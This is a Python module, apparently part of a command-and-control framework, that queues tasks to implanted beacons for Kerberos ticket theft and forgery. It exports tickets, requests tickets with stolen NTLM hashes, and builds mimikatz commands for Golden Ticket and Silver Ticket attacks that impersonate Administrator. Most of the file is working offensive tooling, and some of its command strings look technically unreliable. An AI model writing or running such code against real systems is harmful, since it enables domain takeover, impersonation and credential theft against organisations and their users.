"""
Kerberos Handler — Extract and manipulate Kerberos tickets
"""

import time
import base64
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class KerberosHandler:
    """
    Kerberos ticket manipulation module
    
    Methods:
    - List tickets (klist)
    - Export tickets (klist /export)
    - Ticket requests (kinit)
    - Ticket renewals
    - Golden ticket attack
    - Silver ticket attack
    """
    
    @staticmethod
    def list_tickets(implant_id: str) -> Optional[int]:
        """
        List Kerberos tickets
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, "klist")
    
    @staticmethod
    def list_tickets_verbose(implant_id: str) -> Optional[int]:
        """
        List Kerberos tickets with verbose output
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, "klist -f")
    
    @staticmethod
    def export_tickets(implant_id: str) -> Optional[int]:
        """
        Export all Kerberos tickets
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, "klist /export")
    
    @staticmethod
    def request_ticket(implant_id: str, principal: str, password: str) -> Optional[int]:
        """
        Request a new Kerberos ticket
        
        Args:
            implant_id: Beacon ID
            principal: Principal to authenticate as
            password: Password for authentication
            
        Returns:
            Task ID or None
        """
        # Use kinit with password
        return manager.add_task(
            implant_id,
            f'echo "{password}" | kinit {principal}'
        )
    
    @staticmethod
    def request_ticket_ntlm(implant_id: str, principal: str, hash_value: str) -> Optional[int]:
        """
        Request a Kerberos ticket using NTLM hash (pass-the-hash)
        
        Args:
            implant_id: Beacon ID
            principal: Principal to authenticate as
            hash_value: NTLM hash
            
        Returns:
            Task ID or None
        """
        # Use kinit with NTLM hash
        return manager.add_task(
            implant_id,
            f'kinit -rc4 {hash_value} {principal}'
        )
    
    @staticmethod
    def renew_tickets(implant_id: str) -> Optional[int]:
        """
        Renew all Kerberos tickets
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, "klist -r")
    
    @staticmethod
    def purge_tickets(implant_id: str) -> Optional[int]:
        """
        Purge all Kerberos tickets
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, "klist /purge")
    
    @staticmethod
    def golden_ticket(implant_id: str, krbtgt_hash: str, domain: str, sid: str, user: str = "Administrator") -> Optional[int]:
        """
        Perform Golden Ticket attack
        
        Args:
            implant_id: Beacon ID
            krbtgt_hash: KRBTGT NTLM hash
            domain: Domain name
            sid: Domain SID
            user: Username to impersonate
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'mimikatz.exe "kerberos::golden /domain:{domain} /sid:{sid} /krbtgt:{krbtgt_hash} /user:{user} /id:500 /ptt" exit'
        )
    
    @staticmethod
    def silver_ticket(implant_id: str, service_hash: str, domain: str, sid: str, target: str, service: str) -> Optional[int]:
        """
        Perform Silver Ticket attack
        
        Args:
            implant_id: Beacon ID
            service_hash: Service NTLM hash
            domain: Domain name
            sid: Domain SID
            target: Target service
            service: Service type (cifs, http, etc.)
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'mimikatz.exe "kerberos::golden /domain:{domain} /sid:{sid} /target:{target} /service:{service} /rc4:{service_hash} /user:Administrator /ptt" exit'
        )
    
    @staticmethod
    def parse_klist_output(output: str) -> List[Dict[str, Any]]:
        """
        Parse klist output into structured data
        
        Args:
            output: klist command output
            
        Returns:
            List of ticket dictionaries
        """
        tickets = []
        lines = output.split('\n')
        current = {}
        
        for line in lines:
            line = line.strip()
            
            if "Client:" in line:
                current["client"] = line.split(":", 1)[1].strip()
            elif "Server:" in line:
                current["server"] = line.split(":", 1)[1].strip()
            elif "Ticket etype:" in line or "Encryption Type:" in line:
                current["encryption"] = line.split(":", 1)[1].strip()
            elif "Start Time:" in line:
                current["start_time"] = line.split(":", 1)[1].strip()
            elif "End Time:" in line:
                current["end_time"] = line.split(":", 1)[1].strip()
            elif "Renew Time:" in line:
                current["renew_time"] = line.split(":", 1)[1].strip()
            elif "Flags:" in line:
                current["flags"] = line.split(":", 1)[1].strip()
            
            # When we have a complete ticket
            if current.get("client") and current.get("server") and current.get("encryption"):
                tickets.append(current.copy())
                current = {}
        
        return tickets
